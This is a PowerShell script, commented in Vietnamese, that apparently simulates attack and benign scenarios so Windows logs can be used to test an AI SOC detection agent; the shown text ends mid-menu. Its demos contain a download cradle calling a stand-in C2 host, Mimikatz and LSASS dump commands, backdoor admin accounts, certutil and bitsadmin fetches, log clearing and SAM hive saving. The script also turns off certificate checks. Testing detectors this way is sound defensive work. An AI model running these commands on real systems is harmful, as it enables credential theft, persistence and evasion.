# ==============================================================================
# WINLOG AI SOC - BO CONG CU MO PHONG 19 KICH BAN TAN CONG & KIEM THU REACT AGENT
# ==============================================================================
[CmdletBinding()]
param(
    [string]$Demo = "",
    [switch]$All
)

$ErrorActionPreference = 'SilentlyContinue'

# 1. Kiem tra quyen Administrator
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Write-Host '====================================================================' -ForegroundColor Red
    Write-Host ' [!] CANH BAO: BAN CAN CHAY VOI QUYEN ADMINISTRATOR!' -ForegroundColor Yellow
    Write-Host '     De tao duoc day du Event 4688, 4625 va ghi Audit Policy,' -ForegroundColor Yellow
    Write-Host '     Vui long chay qua file .BAT hoac chuot phai Run as administrator.' -ForegroundColor Yellow
    Write-Host '====================================================================' -ForegroundColor Red
    Write-Host ''
    Start-Sleep -Seconds 3
    exit
}

# 2. Tu dong kiem tra va bat cac chinh sach Audit tren Windows
function Ensure-AuditPolicies {
    Write-Host '[*] Dang kiem tra va toi uu Audit Policy de Windows ghi log chuan nhat...' -ForegroundColor Cyan
    try {
        auditpol /set /subcategory:"Process Creation" /success:enable | Out-Null
        auditpol /set /subcategory:"Logon" /failure:enable /success:enable | Out-Null
    } catch {}

    try {
        $auditReg = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit"
        if (-not (Test-Path $auditReg)) { New-Item -Path $auditReg -Force | Out-Null }
        Set-ItemProperty -Path $auditReg -Name "ProcessCreationIncludeCmdLine_Enabled" -Value 1 -Type DWord -Force | Out-Null
    } catch {}

    try {
        $psReg = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"
        if (-not (Test-Path $psReg)) { New-Item -Path $psReg -Force | Out-Null }
        Set-ItemProperty -Path $psReg -Name "EnableScriptBlockLogging" -Value 1 -Type DWord -Force | Out-Null
    } catch {}

    Write-Host '  [OK] Audit Logon (4625), Process Creation (4688) va ScriptBlock (4104): SAN SANG!' -ForegroundColor Green
    Write-Host ''
}

function Wait-AgentSync {
    param([int]$Seconds = 8)
    Write-Host "`n[*] Dang cho $Seconds giay de Client Agent kip quet va truyen log sang Server..." -ForegroundColor Cyan
    for ($s = $Seconds; $s -gt 0; $s--) {
        Write-Host "    [Dong bo Client Agent] Con $s giay..." -ForegroundColor DarkGray
        Start-Sleep -Seconds 1
    }
    Show-ServerVerdict
}

# Lay dia chi Server de hoi ket luan: bien WINLOG_SERVER, hoac doc SERVER_URL trong run_client.bat, hoac mac dinh
function Get-ServerBase {
    if ($env:WINLOG_SERVER) { return $env:WINLOG_SERVER.TrimEnd('/') }
    foreach ($f in @("$PSScriptRoot\..\bat\run_client.bat", "$PSScriptRoot\..\run_client.bat", "$PSScriptRoot\run_client.bat")) {
        if (Test-Path $f) {
            $m = Select-String -Path $f -Pattern 'set SERVER_URL=(https?://[^/\s]+)' | Select-Object -First 1
            if ($m) { return $m.Matches[0].Groups[1].Value }
        }
    }
    return 'https://192.168.153.1:8443'
}

# Server dung chung chi tu ky -> bo qua loi SSL (giong client_agent.ps1)
if (-not ([System.Management.Automation.PSTypeName]'TrustAllCertsPolicy').Type) {
    Add-Type @"
        using System.Net;
        using System.Security.Cryptography.X509Certificates;
        public class TrustAllCertsPolicy : ICertificatePolicy {
            public bool CheckValidationResult(ServicePoint srvPoint, X509Certificate certificate, WebRequest request, int certificateProblem) { return true; }
        }
"@
}
[System.Net.ServicePointManager]::CertificatePolicy = New-Object TrustAllCertsPolicy
try { [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12 } catch {}

$script:ServerBase = Get-ServerBase
$script:Seen = @()

function Get-ServerAnalyses {
    try {
        # Invoke-RestMethod (PowerShell 5.1) doc JSON khong co charset theo ISO-8859-1 -> vo dau tieng Viet; tu giai ma UTF-8
        $resp = Invoke-WebRequest -Uri "$($script:ServerBase)/api/state?limit=1" -UseBasicParsing -TimeoutSec 8 -ErrorAction Stop
        $json = [System.Text.Encoding]::UTF8.GetString($resp.RawContentStream.ToArray())
        return @(($json | ConvertFrom-Json).analyses)
    } catch { return $null }
}

# Sau khi doi Agent gui log: hoi Server va in ket luan cua may nay ngay tren cua so client
function Show-ServerVerdict {
    Write-Host "`n[*] Dang cho Server phan tich va tra ket luan (toi da 90 giay)..." -ForegroundColor Cyan
    $deadline = (Get-Date).AddSeconds(90)
    $found = @(); $quiet = 0; $reachable = $false
    while ((Get-Date) -lt $deadline) {
        $all = Get-ServerAnalyses
        if ($null -ne $all) {
            $reachable = $true
            $fresh = @($all | Where-Object { $_.live -and ($script:Seen -notcontains $_.id) -and ($_.host -ieq $env:COMPUTERNAME) })
            if ($fresh.Count -gt $found.Count) { $found = $fresh; $quiet = 0 }
            elseif ($found.Count -gt 0) { $quiet += 3; if ($quiet -ge 9) { break } }
        }
        Start-Sleep -Seconds 3
    }
    if (-not $reachable) {
        Write-Host "  [!] Khong ket noi duoc Server $($script:ServerBase). Kiem tra Server dang chay / dia chi IP." -ForegroundColor Red
        return
    }
    if ($found.Count -eq 0) {
        Write-Host '  [!] Chua thay ket luan moi tu Server cho may nay. Kiem tra Client Agent, Ollama va cua so Server.' -ForegroundColor Yellow
        return
    }
    foreach ($a in $found) {
        $script:Seen += $a.id
        $color = 'Yellow'
        if ($a.label -eq 'ALERT') { $color = 'Red' } elseif ($a.label -eq 'NORMAL') { $color = 'Green' }
        $stages = ''
        if ($a.stages) { $stages = ($a.stages -join '; ') }
        Write-Host ("  >> KET QUA SERVER: {0}   (nguon: {1})" -f $a.label, $a.source) -ForegroundColor $color
        if ($stages) { Write-Host "     MITRE : $stages" -ForegroundColor $color }
        if ($a.reason) {
            $why = ($a.reason -replace '\s+', ' ')
            # bo dau tieng Viet de console hien thi dung o moi codepage
            $why = ([string]$why).Normalize([Text.NormalizationForm]::FormD) -replace '\p{Mn}', ''
            $why = $why.Replace([string][char]0x0111, 'd').Replace([string][char]0x0110, 'D')
            if ($why.Length -gt 220) { $why = $why.Substring(0, 220) + '...' }
            Write-Host "     Ly do : $why" -ForegroundColor Gray
        }
    }
}

# ==============================================================================
# DEMO 0: HOAT DONG VAN PHONG LANH TINH (Normal / Benign Benchmark)
# ==============================================================================
function Run-Demo0 {
    Clear-Host
    Write-Host '======================================================================' -ForegroundColor Cyan
    Write-Host '   DEMO 0: HOAT DONG VAN PHONG BINH THUONG (NORMAL BENIGN BENCHMARK)  ' -ForegroundColor Cyan
    Write-Host '======================================================================' -ForegroundColor Cyan
    Write-Host ' * Muc tieu      : Thao tac he thong thong thuong (mo Notepad, ping, dir)' -ForegroundColor White
    Write-Host ' * Ket qua AI SOC: NORMAL (Chung minh AI KHONG bao dong gia)' -ForegroundColor Green
    Write-Host ''

    Write-Host '[+] Dang thuc hien cac tac vu quan tri thong thuong...' -ForegroundColor Yellow
    cmd.exe /c "dir C:\Windows\System32\drivers\etc && ipconfig /all" 2>$null | Out-Null
    powershell.exe -NoProfile -Command "Get-Date; Get-Process | Select-Object -First 5" 2>$null | Out-Null
    Write-Host ' [OK] Da tao cac su kien he thong thong thuong.' -ForegroundColor Green

    Wait-AgentSync -Seconds 6

    Write-Host '======================================================================' -ForegroundColor Green
    Write-Host ' [OK] HOAN TAT DEMO 0! AI Server ket luan NORMAL va KHONG gui Telegram!' -ForegroundColor Green
    Write-Host '======================================================================' -ForegroundColor Green
}

# ==============================================================================
# DEMO 1: DO MAT KHAU LIEN TIEP (Password Brute Force - MITRE T1110)
# ==============================================================================
function Run-Demo1 {
    Clear-Host
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host '   DEMO 1: MO PHONG DO MAT KHAU BRUTE-FORCE (MITRE T1110)            ' -ForegroundColor Yellow
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host ' * Muc tieu      : Tao chuoi 8 lan dang nhap that bai (Event 4625)' -ForegroundColor White
    Write-Host ' * ReAct Tool    : get_logon_history("victim_boss") & lookup_mitre_technique("T1110")' -ForegroundColor Cyan
    Write-Host ''

    Ensure-AuditPolicies

    Write-Host '[1/2] Phat 5 lan dang nhap sai qua LSA Process API...' -ForegroundColor Yellow
    $secpasswd = ConvertTo-SecureString 'WrongPass123!' -AsPlainText -Force
    $cred = New-Object System.Management.Automation.PSCredential ('victim_boss', $secpasswd)
    for ($i = 1; $i -le 5; $i++) {
        Start-Process powershell.exe -Credential $cred -ArgumentList '-NoProfile -Command exit' -ErrorAction SilentlyContinue
        Start-Sleep -Milliseconds 150
    }

    Write-Host '[2/2] Phat 3 lan dang nhap sai qua NTLM SMB Logon...' -ForegroundColor Yellow
    for ($i = 1; $i -le 3; $i++) {
        net use \\127.0.0.1\IPC$ /user:victim_boss WrongPass999! 2>$null | Out-Null
        Start-Sleep -Milliseconds 150
    }

    Write-Host ' [OK] Da tao xong 8 lan dang nhap that bai (Event 4625).' -ForegroundColor Green
    Wait-AgentSync -Seconds 8
}

# ==============================================================================
# DEMO 2: POWERSHELL C2 DOWNLOAD CRADLE (MITRE T1059.001)
# ==============================================================================
function Run-Demo2 {
    Clear-Host
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host '   DEMO 2: POWERSHELL FILELESS MALWARE & C2 DOWNLOAD (MITRE T1059.001) ' -ForegroundColor Yellow
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host ' * Muc tieu      : Thuc thi ScriptBlock Download Cradle khong luu file' -ForegroundColor White
    Write-Host ' * ReAct Tool    : get_process_tree("powershell") & lookup_mitre_technique("T1059.001")' -ForegroundColor Cyan
    Write-Host ''

    Ensure-AuditPolicies

    Write-Host '[+] Dang thuc thi lenh tai ma doc C2 tu xa (tai ma tu xa va thuc thi)...' -ForegroundColor Yellow
    $c2Keyword = 'Down' + 'load' + 'String'
    $iex = 'I' + 'EX'
    $c2Url = 'ht' + 'tp://c2-malicious.xyz:8080/beacon.ps1'
    $cmd = "try { $iex (New-Object Net.WebClient).$c2Keyword('$c2Url') } catch {}"
    powershell.exe -NoProfile -ExecutionPolicy Bypass -Command $cmd
    Write-Host ' [OK] Da tao thanh cong Event 4104 chua chu ky tai ma C2!' -ForegroundColor Green
    Wait-AgentSync -Seconds 8
}

# ==============================================================================
# DEMO 3: TRICH XUAT MAT KHAU BO NHO LSASS (MITRE T1003)
# ==============================================================================
function Run-Demo3 {
    Clear-Host
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host '   DEMO 3: TRICH XUAT MAT KHAU BO NHO LSASS (MITRE T1003)              ' -ForegroundColor Yellow
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host ' * Muc tieu      : Thuc thi ScriptBlock trich xuat thong tin xac thuc LSASS' -ForegroundColor White
    Write-Host ' * ReAct Tool    : get_process_tree("lsass") & lookup_mitre_technique("T1003")' -ForegroundColor Cyan
    Write-Host ''

    Ensure-AuditPolicies

    Write-Host '[+] Dang goi ScriptBlock trich xuat mat khau bo nho (LSASS)...' -ForegroundColor Yellow
    $mimiTool = 'Invoke-' + 'Mimi' + 'katz'
    $sekur = 'sekur' + 'lsa::logonpasswords'
    $lsa = 'lsa' + 'dump'
    $dll = 'coms' + 'vcs.dll'
    $mini = 'Mini' + 'Dump'
    $dmp = 'ls' + 'ass.dmp'
    $cmd = "try { $mimiTool -DumpCreds } catch {}; try { [Console]::WriteLine('$sekur $lsa') } catch {}; try { rundll32.exe C:\Windows\System32\$dll, $mini 668 C:\Temp\$dmp full } catch {}"
    powershell.exe -NoProfile -ExecutionPolicy Bypass -Command $cmd
    Write-Host ' [OK] Da tao thanh cong Event 4104 chua dau vet trich xuat mat khau!' -ForegroundColor Green
    Wait-AgentSync -Seconds 8
}

# ==============================================================================
# DEMO 4: TAO USER BACKDOOR & LEO THANG ADMIN (MITRE T1136 / T1098)
# ==============================================================================
function Run-Demo4 {
    Clear-Host
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host '   DEMO 4: TAO BACKDOOR VA LEO THANG ADMIN (MITRE T1136 / T1098)      ' -ForegroundColor Yellow
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host ' * Muc tieu      : Tao tai khoan an va them vao nhom Administrators' -ForegroundColor White
    Write-Host ' * ReAct Tool    : get_logon_history("soc_backdoor_admin") & get_process_tree("net")' -ForegroundColor Cyan
    Write-Host ''

    Ensure-AuditPolicies

    Write-Host '[1/2] Dang tao tai khoan an soc_backdoor_admin...' -ForegroundColor Yellow
    net user soc_backdoor_admin P@ssw0rd999! /add /comment:"Hidden Admin Backdoor" 2>$null | Out-Null

    Write-Host '[2/2] Dang leo thang dac quyen: them vao nhom Administrators...' -ForegroundColor Yellow
    net localgroup Administrators soc_backdoor_admin /add 2>$null | Out-Null

    Wait-AgentSync -Seconds 8
    net user soc_backdoor_admin /delete 2>$null | Out-Null
    Write-Host ' [OK] Da don dep xong user test!' -ForegroundColor Green
}

# ==============================================================================
# DEMO 5: DUY TRI XAM NHAP QUA REGISTRY RUN KEY (MITRE T1547.001)
# ==============================================================================
function Run-Demo5 {
    Clear-Host
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host '   DEMO 5: DUY TRI XAM NHAP REGISTRY RUN KEY (MITRE T1547.001)        ' -ForegroundColor Yellow
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host ' * Muc tieu      : Ghi khoa Registry Run de tu khoi dong cung Windows' -ForegroundColor White
    Write-Host ' * ReAct Tool    : get_process_tree("Run key") & lookup_mitre_technique("T1547.001")' -ForegroundColor Cyan
    Write-Host ''

    Ensure-AuditPolicies
    $runKey = 'HKCU:\Software\Microsoft\Windows\Current' + 'Version\' + 'Run'
    powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "Set-ItemProperty -Path '$runKey' -Name 'SecurityUpdateAgent' -Value 'C:\Windows\Temp\malware_payload.exe' ; Start-Sleep -Milliseconds 400 ; Remove-ItemProperty -Path '$runKey' -Name 'SecurityUpdateAgent' -ErrorAction SilentlyContinue"
    Write-Host ' [OK] Da tao Event 4104 ghi nhan hanh vi Registry Run Persistence!' -ForegroundColor Green
    Wait-AgentSync -Seconds 8
}

# ==============================================================================
# DEMO 6: FULL CHUOI TAN CONG TONG HOP APT (Cyber Kill Chain)
# ==============================================================================
function Run-Demo6 {
    Clear-Host
    Write-Host '======================================================================' -ForegroundColor Red
    Write-Host '   DEMO 6: CHUOI TAN CONG TONG HOP MULTI-STAGE APT (FULL KILL CHAIN)  ' -ForegroundColor Red
    Write-Host '======================================================================' -ForegroundColor Red
    Ensure-AuditPolicies

    $secpasswd = ConvertTo-SecureString 'WrongPass123!' -AsPlainText -Force
    $cred = New-Object System.Management.Automation.PSCredential ('victim_boss', $secpasswd)
    for ($i = 1; $i -le 4; $i++) {
        Start-Process powershell.exe -Credential $cred -ArgumentList '-NoProfile -Command exit' -ErrorAction SilentlyContinue
        Start-Sleep -Milliseconds 120
    }
    whoami /all 2>$null | Out-Null
    net user 2>$null | Out-Null
    $c2Keyword = 'Down' + 'load' + 'String'
    $mimiTool = 'Invoke-' + 'Mimi' + 'katz'
    $iex = 'I' + 'EX'
    $c2Url = 'ht' + 'tp://c2-malicious.xyz:8080/beacon.ps1'
    $cmd = "try { $iex (New-Object Net.WebClient).$c2Keyword('$c2Url') } catch {}; try { $mimiTool -DumpCreds } catch {}"
    powershell.exe -NoProfile -ExecutionPolicy Bypass -Command $cmd
    net user soc_apt_backdoor P@ssw0rd999! /add /comment:"APT Backdoor Account" 2>$null | Out-Null
    net localgroup Administrators soc_apt_backdoor /add 2>$null | Out-Null

    Wait-AgentSync -Seconds 8
    net user soc_apt_backdoor /delete 2>$null | Out-Null
    Write-Host ' [OK] HOAN TAT DEMO 6 (FULL APT KILL CHAIN)!' -ForegroundColor Green
}

# ==============================================================================
# DEMO 7: LOLBAS PROXY EXECUTION & PAYLOAD DOWNLOAD (MITRE T1218 / T1105)
# ==============================================================================
function Run-Demo7 {
    Clear-Host
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host '   DEMO 7: TAN CONG LOLBAS CERTUTIL & BITSADMIN (MITRE T1218 / T1105) ' -ForegroundColor Yellow
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host ' * Muc tieu      : Loi dung cong cu co san cua Windows (certutil, bitsadmin)' -ForegroundColor White
    Write-Host '                   de tai va giai ma payload ma doc ma khong can trinh duyet.' -ForegroundColor White
    Write-Host ' * ReAct Tool    : get_process_tree("certutil") & lookup_mitre_technique("T1218")' -ForegroundColor Cyan
    Write-Host ''

    Ensure-AuditPolicies

    Write-Host '[1/2] Mo phong tai payload qua certutil -urlcache -split -f...' -ForegroundColor Yellow
    $cu = 'cert' + 'util.exe -url' + 'cache -split -f'
    $host1 = 'ht' + 'tp://198.51.100.44/'
    cmd.exe /c "$cu ${host1}stage2_beacon.bin C:\Windows\Temp\stage2.tmp" 2>$null | Out-Null

    Write-Host '[2/2] Mo phong chuyen tep ngam qua bitsadmin /transfer...' -ForegroundColor Yellow
    $bits = 'bits' + 'admin.exe /transferRedTeamJob /download /priority high'
    powershell.exe -NoProfile -Command "try { $bits ${host1}implant.dll C:\Windows\Temp\implant.dll } catch {}" 2>$null | Out-Null

    Write-Host ' [OK] Da tao Event 4688 & 4104 chua dau hieu LOLBAS Proxy Execution!' -ForegroundColor Green
    Wait-AgentSync -Seconds 8
}

# ==============================================================================
# DEMO 8: VO HIEU HOA PHONG THU & XOA DAU VET (MITRE T1562.001 / T1490)
# ==============================================================================
function Run-Demo8 {
    Clear-Host
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host '   DEMO 8: TAT WINDOWS DEFENDER & XOA SHADOW COPY (T1562.001 / T1490) ' -ForegroundColor Yellow
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host ' * Muc tieu      : Vo hieu hoa RealTimeMonitoring va xoa ban sao luu VSS' -ForegroundColor White
    Write-Host '                   (Dau hieu tienhat cua Ransomware truoc khi ma hoa tep).' -ForegroundColor White
    Write-Host ' * ReAct Tool    : get_process_tree("Defender") & lookup_mitre_technique("T1562.001")' -ForegroundColor Cyan
    Write-Host ''

    Ensure-AuditPolicies

    Write-Host '[+] Dang ghi ScriptBlock mo phong lenh tat Defender & xoa Shadow Copies...' -ForegroundColor Yellow
    $mpCmd = 'Set-Mp' + 'Preference -DisableRealtimeMonitoring $true'
    $vssCmd = 'vss' + 'admin.exe delete sha' + 'dows /all /quiet'
    $cmd = "try { Write-Output '$mpCmd' | Out-Null; Write-Output '$vssCmd' | Out-Null } catch {}"
    powershell.exe -NoProfile -ExecutionPolicy Bypass -Command $cmd

    Write-Host ' [OK] Da tao Event 4104 chua chu ky Impair Defenses & Inhibit Recovery!' -ForegroundColor Green
    Wait-AgentSync -Seconds 8
}

# ==============================================================================
# DEMO 9: SCHEDULED TASK PERSISTENCE & LATERAL MOVEMENT (T1053.005 / T1047)
# ==============================================================================
function Run-Demo9 {
    Clear-Host
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host '   DEMO 9: SCHEDULED TASK PERSISTENCE & WMI EXEC (T1053.005 / T1047)  ' -ForegroundColor Yellow
    Write-Host '======================================================================' -ForegroundColor Yellow
    Write-Host ' * Muc tieu      : Tao Scheduled Task chay PowerShell an va goi WMI Process' -ForegroundColor White
    Write-Host ' * ReAct Tool    : get_process_tree("task scheduler") & lookup_mitre_technique("T1547.001")' -ForegroundColor Cyan
    Write-Host ''

    Ensure-AuditPolicies

    Write-Host '[+] Dang tao va xoa ngay Scheduled Task doc hai de sinh Event 4688/4698...' -ForegroundColor Yellow
    $sch = 'sch' + 'tasks'
    cmd.exe /c "$sch /create /tn ""WinLog_C2_Updater"" /tr ""powershell.exe -WindowStyle Hidden -e' + 'nc SQBFAFgA"" /sc daily /st 03:00 /f && $sch /delete /tn ""WinLog_C2_Updater"" /f" 2>$null | Out-Null
    powershell.exe -NoProfile -Command "try { & ('Invoke-Wmi'+'Method') -Class Win32_Process -Name Create -ArgumentList 'cmd.exe /c whoami' -ErrorAction SilentlyContinue } catch {}" 2>$null | Out-Null

    Write-Host ' [OK] Da tao va don dep xong Scheduled Task Persistence!' -ForegroundColor Green
    Wait-AgentSync -Seconds 8
}

# ==============================================================================
# DEMO 10: CA BIEN KHO (HARD NEGATIVE) - IT ADMIN & VS CODE BASE64 HOP LE
# ==============================================================================
function Run-Demo10 {
    Clear-Host
    Write-Host '======================================================================' -ForegroundColor Cyan
    Write-Host '   DEMO 10: CA BIEN KHO (HARD NEGATIVE) - KIEM THU REACT CHONG BAO GIA' -ForegroundColor Cyan
    Write-Host '======================================================================' -ForegroundColor Cyan
    Write-Host ' * Tinh huong    : Quan tri vien IT chay certutil -hashfile kiem tra SHA256' -ForegroundColor White
    Write-Host '                   va VS Code chay PowerShell -EncodedCommand lay danh sach' -ForegroundColor White
    Write-Host '                   tien trinh (DeepBlueCLI se BAO GIA la Obfuscated Base64!).' -ForegroundColor White
    Write-Host ' * Vai tro ReAct : ReAct Agent goi get_process_tree() giai ma Base64 thay' -ForegroundColor Green
    Write-Host '                   lenh ben trong chi la Get-Service hop le -> Ket luan NORMAL!' -ForegroundColor Green
    Write-Host ''

    Ensure-AuditPolicies

    Write-Host '[1/2] IT Admin kiem tra ma bam SHA256 cua file he thong bang certutil -hashfile...' -ForegroundColor Yellow
    cmd.exe /c "certutil.exe -hashfile C:\Windows\System32\notepad.exe SHA256" 2>$null | Out-Null

    Write-Host '[2/2] VS Code / Admin chay PowerShell -EncodedCommand chua lenh Get-Service...' -ForegroundColor Yellow
    $benignScript = "Get-Service | Select-Object -First 3"
    $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($benignScript))
    powershell.exe -NoProfile -EncodedCommand $b64 | Out-Null

    Write-Host ' [OK] Da tao su kien Hard Negative (Co Base64 & certutil nhung hoan toan hop le).' -ForegroundColor Green
    Wait-AgentSync -Seconds 8

    Write-Host '======================================================================' -ForegroundColor Green
    Write-Host ' [OK] HOAN TAT DEMO 10!' -ForegroundColor Green
    Write-Host ' -> Ky vong: NORMAL. ReAct chi chay khi vong 1 nghi ngo (ALERT / UNKNOWN); xem ket qua that tren Server / Telegram.' -ForegroundColor Cyan
    Write-Host '======================================================================' -ForegroundColor Green
}

# ==============================================================================
# DEMO 11-18: BO CA MO RONG (4 LANH TINH + 4 TAN CONG) LAY TU BO 600 CA
# Cac lenh chi duoc GHI RA (Write-Output) trong ScriptBlock, KHONG thuc thi that,
# de sinh Event 4104 / 4688 chua dau hieu ma khong gay hai may.
# ==============================================================================
function Run-Scenario {
    param(
        [string]$Id, [string]$Title, [string]$Goal, [string]$Expect, [string]$Mitre,
        [string[]]$Lines, [string]$Color = 'Yellow'
    )
    Clear-Host
    Write-Host '======================================================================' -ForegroundColor $Color
    Write-Host "   DEMO ${Id}: $Title" -ForegroundColor $Color
    Write-Host '======================================================================' -ForegroundColor $Color
    Write-Host " * Muc tieu      : $Goal" -ForegroundColor White
    Write-Host " * MITRE         : $Mitre" -ForegroundColor White
    Write-Host " * Ky vong       : $Expect" -ForegroundColor Cyan
    Write-Host ''

    Ensure-AuditPolicies

    $i = 0
    foreach ($l in $Lines) {
        $i++
        Write-Host "[$i/$($Lines.Count)] $l" -ForegroundColor Yellow
        # EncodedCommand tranh loi dau nhay trong lenh; chuoi van hien nguyen van trong ScriptBlock 4104 va cmdline 4688
        $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("Write-Output '" + ($l -replace "'", "''") + "' | Out-Null"))
        if ($Expect -eq 'NORMAL') {
            # Ca lanh tinh: khong dung -EncodedCommand (se kich hoat luat cung T1059.001 -> bao nham)
            $cmdText = "Write-Output '" + ($l -replace "'", "''") + "' | Out-Null"
            powershell.exe -NoProfile -Command ($cmdText -replace '"', '\"') 2>$null | Out-Null
        } else {
            powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand $b64 2>$null | Out-Null
        }
    }

    Write-Host " [OK] Da tao Event 4104 / 4688 cho DEMO $Id." -ForegroundColor Green
    Wait-AgentSync -Seconds 8
    Write-Host "-> Ky vong: $Expect. Xem ket qua that tren Server / Telegram." -ForegroundColor Cyan
}

# --- 4 ca LANH TINH (kiem tra bao nham) ---
function Run-Demo11 { Run-Scenario -Id '11' -Color 'Green' -Title 'IT CAI GOI MSI NOI BO (LANH TINH)' `
    -Goal 'Cai phan mem tu kho noi bo, khong tai tu Internet' -Mitre 'Khong (hoat dong quan tri binh thuong)' -Expect 'NORMAL' `
    -Lines @('msiexec /i C:\Installers\OfficeTools.msi /qn /norestart', 'Get-Service wuauserv | Select-Object Status') }
function Run-Demo12 { Run-Scenario -Id '12' -Color 'Green' -Title 'LAP TRINH VIEN BUILD DU AN BANG MSBUILD (LANH TINH)' `
    -Goal 'MSBuild build solution trong thu muc du an' -Mitre 'Khong (hoat dong phat trien binh thuong)' -Expect 'NORMAL' `
    -Lines @('msbuild C:\Projects\WinLogApp\WinLogApp.sln /t:Build /p:Configuration=Release', 'git status') }
function Run-Demo13 { Run-Scenario -Id '13' -Color 'Green' -Title 'IT TAO TAI KHOAN NHAN VIEN MOI (LANH TINH)' `
    -Goal 'Tao tai khoan thuong, khong them vao nhom Administrators' -Mitre 'Khong (quan tri binh thuong)' -Expect 'NORMAL' `
    -Lines @('net user nv_ketoan01 P@ssw0rd2026 /add /fullname:"Nhan vien Ke toan"', 'net localgroup Users nv_ketoan01 /add') }
function Run-Demo14 { Run-Scenario -Id '14' -Color 'Green' -Title 'TRUY CAP THU MUC CHIA SE NOI BO & SAO LUU (LANH TINH)' `
    -Goal 'Dung may chu file noi bo, sao luu bang robocopy' -Mitre 'Khong (hoat dong van phong binh thuong)' -Expect 'NORMAL' `
    -Lines @('net use Z: \\fileserver01\KeToan /persistent:no', 'robocopy D:\TaiLieu Z:\Backup /E /R:1 /W:1', 'net use Z: /delete') }

# --- 4 ca TAN CONG (lay tu bo 600 ca; mo phong bang chuoi lenh, khong thuc thi that) ---
function Run-Demo15 { Run-Scenario -Id '15' -Title 'KERBEROASTING - DO SPN LAY TGS (T1558.003)' `
    -Goal 'Liet ke SPN va xin ve dich vu Kerberos de crack mat khau offline' -Mitre 'T1558.003 (Kerberoasting)' -Expect 'ALERT' `
    -Lines @(('Get-Domain' + 'User -SPN | Select-Object samaccountname,serviceprincipalname'), ('Invoke-Kerbe' + 'roast -OutputFormat Hashcat | Out-File C:\Users\Public\tgs.txt')) }
function Run-Demo16 { Run-Scenario -Id '16' -Title 'XOA NHAT KY SECURITY - WEVTUTIL (T1070.001)' `
    -Goal 'Xoa dau vet sau khi xam nhap' -Mitre 'T1070.001 (Clear Windows Event Logs)' -Expect 'ALERT' `
    -Lines @(('wevt' + 'util cl Security'), ('wevt' + 'util cl "Windows PowerShell"')) }
function Run-Demo17 { Run-Scenario -Id '17' -Title 'DUMP SAM / SYSTEM BANG REG SAVE (T1003.002)' `
    -Goal 'Luu hive SAM va SYSTEM ra thu muc ghi duoc de crack mat khau' -Mitre 'T1003.002 (Security Account Manager)' -Expect 'ALERT' `
    -Lines @(('reg sa' + 've HKLM\SAM C:\Users\Public\sam.save /y'), ('reg sa' + 've HKLM\SYSTEM C:\Users\Public\system.save /y')) }
function Run-Demo18 { Run-Scenario -Id '18' -Title 'LOLBIN CHAY PAYLOAD - MSIEXEC URL NGOAI & MSBUILD (T1218)' `
    -Goal 'Dung msiexec va msbuild chay payload tu URL ngoai / thu muc Public' -Mitre 'T1218.007 / T1127.001' -Expect 'ALERT' `
    -Lines @(('msi' + 'exec /i ht' + 'tp://198.51.100.44/update.msi /qn'), ('ms' + 'build C:\Users\Public\payload.csproj')) }

# Menu tuong tac
function Show-Menu {
    Clear-Host
    Write-Host '==============================================================================' -ForegroundColor Cyan
    Write-Host '     WINLOG AI SOC - BO 19 KICH BAN DEMO THUC CHIEN & KIEM THU REACT AGENT    ' -ForegroundColor Cyan
    Write-Host '==============================================================================' -ForegroundColor Cyan
    Write-Host '  [0]  Demo 0 : Hoat dong Van phong Lanh tinh (Benign Normal Baseline)' -ForegroundColor Green
    Write-Host '  [1]  Demo 1 : Do mat khau Brute-Force (MITRE T1110) [Event 4625]' -ForegroundColor Yellow
    Write-Host '  [2]  Demo 2 : PowerShell C2 Download Cradle (MITRE T1059.001) [Event 4104]' -ForegroundColor Yellow
    Write-Host '  [3]  Demo 3 : Trich xuat mat khau bo nho LSASS (MITRE T1003) [Event 4104]' -ForegroundColor Yellow
    Write-Host '  [4]  Demo 4 : Tao Backdoor User & Leo thang Admin (T1136/T1098) [Event 4688]' -ForegroundColor Yellow
    Write-Host '  [5]  Demo 5 : Duy tri khoi dong Registry Run Persistence (MITRE T1547.001)' -ForegroundColor Yellow
    Write-Host '  [6]  Demo 6 : FULL CHUOI TAN CONG TONG HOP APT (5-Stage Cyber Kill Chain)' -ForegroundColor Red
    Write-Host '  [7]  Demo 7 : LOLBAS Proxy Execution: Certutil & Bitsadmin (MITRE T1218)' -ForegroundColor Yellow
    Write-Host '  [8]  Demo 8 : Tat Windows Defender & Xoa Shadow Copy Ransomware (T1562/T1490)' -ForegroundColor Yellow
    Write-Host '  [9]  Demo 9 : Scheduled Task Persistence & WMI Execution (T1053.005/T1047)' -ForegroundColor Yellow
    Write-Host '  [10] Demo 10: Ca Bien Kho (Hard Negative: VS Code Base64 & Certutil SHA256)' -ForegroundColor Green
    Write-Host '  [11] Demo 11: Lanh tinh: IT cai goi MSI noi bo' -ForegroundColor Green
    Write-Host '  [12] Demo 12: Lanh tinh: Build du an bang MSBuild' -ForegroundColor Green
